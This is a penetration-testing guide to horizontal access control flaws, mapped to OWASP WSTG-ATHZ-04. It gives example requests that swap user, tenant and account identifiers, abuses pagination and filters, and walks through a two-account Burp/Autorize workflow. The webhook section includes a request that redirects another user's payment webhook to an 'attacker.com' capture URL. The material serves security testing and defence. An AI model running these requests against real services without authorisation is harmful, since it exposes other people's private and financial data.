# Horizontal Access Control Testing

> **OWASP Mapping:** WSTG-ATHZ-04 — Testing for Horizontal Access Control
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-639 — Authorization Bypass Through User-Controlled Key
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Horizontal access control failures occur when a user at a given privilege level can access resources belonging to another user at the same privilege level. Unlike vertical privilege escalation (user to admin), horizontal access control violations involve peers accessing each other's data — User A reading User B's messages, or Tenant X modifying Tenant Y's configuration.

These vulnerabilities are often more prevalent than vertical escalation because developers tend to focus on role-based restrictions (can this user type do this action?) while neglecting ownership checks (does this user own this specific resource?). The result is that any authenticated user can access any other user's data simply by manipulating object identifiers.

Detection risk is Low because horizontal access violations produce perfectly valid HTTP requests. The server sees an authenticated user making a well-formed request to a legitimate endpoint — only the object reference is wrong. There is no anomalous traffic pattern to trigger alerts.

---

## Technical Deep-Dive

### Horizontal vs. Vertical Access Control Failures

Understanding the distinction is essential for proper testing and reporting.

**Vertical failure:** A regular user accesses admin functionality.
```
Regular user → GET /admin/users → 200 OK (should be 403)
```

**Horizontal failure:** User A accesses User B's data at the same privilege level.
```
User A → GET /api/users/B/profile → 200 OK with User B's data
```

**Diagonal failure:** A combination where horizontal access also implies privilege escalation.
```
User A (basic plan) → GET /api/users/B/premium-content → 200 OK
(User B is on a premium plan; User A accesses premium content via User B's reference)
```

### Accessing Other Users' Data via Parameter Manipulation

The core testing technique: identify parameters that reference user-specific resources and substitute another user's identifiers.

**Common parameter locations:**

URL path:
```
GET /api/users/4821/orders → Change to /api/users/4822/orders
```

Query parameters:
```
GET /messages?inbox=user4821 → Change to ?inbox=user4822
```

POST body:
```json
POST /api/transfer
{
  "from_account": "ACC-4821",
  "to_account": "ACC-9999",
  "amount": 100
}
// Change from_account to another user's account
```

Headers:
```
GET /api/data
X-User-Context: 4821 → Change to 4822
```

Cookies:
```
Cookie: user_id=4821; session=abc123
// Change user_id while keeping valid session
```

**Systematic approach:**
1. Create two test accounts (User A and User B)
2. As User A, perform all application functions and record every request
3. Identify all parameters that reference User A's identity or resources
4. Replay each request, substituting User B's identifiers
5. Compare responses — any successful data access is a finding

### Multi-Tenant Isolation Testing Methodology

Multi-tenant applications (SaaS platforms) require isolation between tenants. Failures here can expose entire organizations' data.

**Tenant identifier locations to manipulate:**
```
# Subdomain-based tenancy
https://tenant-a.app.com/api/data → Try tenant-b.app.com with Tenant A's cookie

# Header-based tenancy
X-Tenant-Id: tenant-a → Change to tenant-b
X-Org-Id: org-001 → Change to org-002

# Path-based tenancy
/api/tenants/tenant-a/users → Change to /api/tenants/tenant-b/users

# Query-based tenancy
/api/data?org=tenant-a → Change to ?org=tenant-b
```

**Multi-tenant testing checklist:**
1. Identify how the application determines tenant context (subdomain, header, path, database)
2. Attempt to access Tenant B's resources using Tenant A's session
3. Test tenant switching — does the application allow changing tenant context without re-authentication?
4. Test shared resources — are resources that belong to multiple tenants properly scoped?
5. Test admin functions — can Tenant A's admin see or modify Tenant B's configuration?
6. Test API keys — does an API key scoped to Tenant A work against Tenant B's endpoints?

### API Endpoint User Isolation Testing

REST APIs are the most common source of horizontal access control failures.

**Standard CRUD operations to test:**
```
# Read another user's resources
GET /api/users/{other_user_id}/profile
GET /api/users/{other_user_id}/orders
GET /api/users/{other_user_id}/documents

# Modify another user's resources
PUT /api/users/{other_user_id}/settings
PATCH /api/users/{other_user_id}/email

# Delete another user's resources
DELETE /api/users/{other_user_id}/payment-methods
DELETE /api/users/{other_user_id}/documents/{doc_id}

# Actions on another user's behalf
POST /api/users/{other_user_id}/orders
POST /api/users/{other_user_id}/messages
```

**Test every HTTP method independently.** Authorization may be enforced on GET but not PUT, or on individual resource access but not collection endpoints.

### Cross-User Data Access via Predictable Patterns

Even without knowing specific user IDs, predictable patterns enable discovery.

**Email-based endpoints:**
```
GET /api/users/lookup?email=victim@company.com
GET /api/profile/victim@company.com
```

**Username-based endpoints:**
```
GET /api/users/john.doe/settings
```

**Sequential resource IDs:**
```
GET /api/invoices/INV-2025-0001  (your invoice)
GET /api/invoices/INV-2025-0002  (someone else's invoice)
```

**Timestamp-based references:**
```
GET /api/exports/export_20250307_143022.csv  (your export)
GET /api/exports/export_20250307_143055.csv  (someone's export from 33 seconds later)
```

### Shared Resource Access Control

Applications with collaboration features must enforce fine-grained access on shared resources.

**Documents and files:**
```
# User A shares a document with User B (read-only)
# Test: Can User B modify the document?
PUT /api/documents/shared-doc-123
{
  "content": "Modified by User B"
}

# Test: Can User C (not shared) access the document?
GET /api/documents/shared-doc-123
```

**Projects and groups:**
```
# User A is a member of Project X
# User B is NOT a member of Project X
# Test: Can User B access Project X resources?
GET /api/projects/X/tasks
POST /api/projects/X/comments
DELETE /api/projects/X/files/report.pdf
```

**Permission escalation in shared contexts:**
```
# User A is a viewer in a shared workspace
# Test: Can User A perform editor actions?
PUT /api/workspaces/ws-123/config
POST /api/workspaces/ws-123/invite
DELETE /api/workspaces/ws-123/members/user-c
```

### Two-Account Testing Methodology

The most reliable approach for horizontal access control testing.

**Setup:**
1. Create Account A and Account B with identical privilege levels
2. Use two browser sessions (or Burp with session handling rules)
3. Record Account A's session token and Account B's session token

**Testing workflow:**
1. Perform all actions as Account A, generating a complete request history in Burp
2. For each request, identify user-specific parameters
3. Use Burp Repeater to replay Account A's requests with Account B's session token
4. Use Burp Repeater to replay Account A's requests with Account A's session but Account B's resource IDs
5. Document every case where cross-account access succeeds

**Key scenarios to test:**
- Account A reads Account B's data
- Account A modifies Account B's data
- Account A deletes Account B's data
- Account A performs actions on Account B's behalf
- Account A accesses Account B's linked/associated resources (sub-resources)

### Bulk Data Exposure Through Pagination Manipulation

Even when individual access is controlled, collection endpoints may leak data.

**Testing pagination:**
```
GET /api/messages?page=1&per_page=10         (normal request)
GET /api/messages?page=1&per_page=10000      (request all records)
GET /api/messages?page=1&per_page=10&all=true (override user filter)
```

**Filter manipulation:**
```
GET /api/orders?user_id=me               (normal — returns your orders)
GET /api/orders                           (remove filter — returns all orders?)
GET /api/orders?user_id=*                 (wildcard)
GET /api/orders?user_id[]=4821&user_id[]=4822  (array parameter)
```

**Sort and search exploitation:**
```
GET /api/users?sort=created_at&order=asc   (enumerate users by creation date)
GET /api/users?search=a                    (search returns users matching 'a')
GET /api/documents?q=confidential          (search across all users' documents)
```

### Webhook and Notification Endpoint Isolation

Webhooks and notification systems often have weaker access controls.

**Webhook testing:**
```
# List another user's webhooks
GET /api/users/4822/webhooks

# Modify another user's webhook URL (redirect their notifications)
PUT /api/webhooks/webhook-456
{
  "url": "https://attacker.com/capture",
  "events": ["payment.received"]
}

# Trigger another user's webhook
POST /api/webhooks/webhook-456/test
```

**Notification endpoints:**
```
# Read another user's notifications
GET /api/notifications?user_id=4822

# Mark another user's notifications as read
POST /api/notifications/mark-read
{
  "user_id": "4822",
  "notification_ids": ["n1", "n2"]
}
```

### Burp Autorize for Automated Horizontal Testing

Autorize is the most efficient tool for horizontal access control testing when configured with two same-privilege sessions.

**Setup for horizontal testing:**
1. Log in as User A in the primary browser (Burp intercepts these requests)
2. Log in as User B in a separate browser
3. Copy User B's session cookie or Authorization header
4. In Autorize, paste User B's credentials in the replacement field

**Configuring scope:**
1. Set the target domain in Interception Filters
2. Exclude endpoints that do not involve user-specific data (login, static assets, public pages)
3. Enable "Check unauthenticated" to also test without any credentials

**Running the test:**
1. Enable Autorize
2. Browse the application as User A, performing all user-specific actions
3. Autorize replays each request with User B's cookie
4. Red entries indicate User B can access User A's data — horizontal access control failure

**Match-and-Replace rules for user context switching:**
An alternative to Autorize for quick manual testing.

1. Burp → Proxy → Options → Match and Replace
2. Add a rule:
   - Type: Request header
   - Match: `Cookie: session=user_a_token`
   - Replace: `Cookie: session=user_b_token`
   - Enabled: toggle on/off as needed
3. Browse as User A with the rule enabled — all requests automatically use User B's session
4. Observe which pages return User A's data vs. User B's data vs. access denied

**Handling complex authentication:**
For applications using multiple authentication tokens (JWT + CSRF + custom headers):
1. Configure Autorize with the primary auth token (JWT)
2. Use Burp's session handling rules for CSRF token rotation
3. Add additional Match-and-Replace rules for custom headers

---

## Detection & Mitigation Awareness

### What Defenders Implement

- **Object-level authorization:** Every data access verifies that the requesting user owns or has permission for the specific object.
- **Indirect references:** Server-side mapping from session-specific indices to actual resource IDs.
- **Tenant isolation at the data layer:** Database queries always include tenant context (WHERE tenant_id = ?).
- **API gateway enforcement:** Centralized authorization at the gateway layer before requests reach backend services.
- **Anomaly detection:** Monitoring for users accessing resources they have never accessed before or accessing resources in unusual patterns.

### Testing Considerations

- Always obtain explicit authorization before testing with real user data. Use dedicated test accounts.
- Horizontal access control failures are often systemic — if one endpoint is vulnerable, many others likely are too.
- Test both the API layer and any supplementary access methods (GraphQL, WebSocket, server-sent events).
- Report findings with clear impact descriptions — "User A can read User B's medical records" is more compelling than "horizontal IDOR on /api/records endpoint."

---

## Cross-References

- [IDOR](idor.md) — Direct object reference manipulation techniques
- [REST API Testing](../09-api-and-modern-stack/rest-api-testing.md) — API-specific access control testing
- [Privilege Escalation](privilege-escalation.md) — Vertical access control failures
- [RBAC Testing](rbac-testing.md) — Systematic role-permission matrix testing

---

## References

- OWASP WSTG — Testing for Horizontal Access Control (WSTG-ATHZ-04)
- OWASP Top 10 2021 — A01: Broken Access Control
- CWE-639: Authorization Bypass Through User-Controlled Key
- OWASP API Security Top 10 — API1: Broken Object Level Authorization
- PortSwigger Web Security Academy — Access Control
- Autorize Burp Extension — https://github.com/PortSwigger/autorize
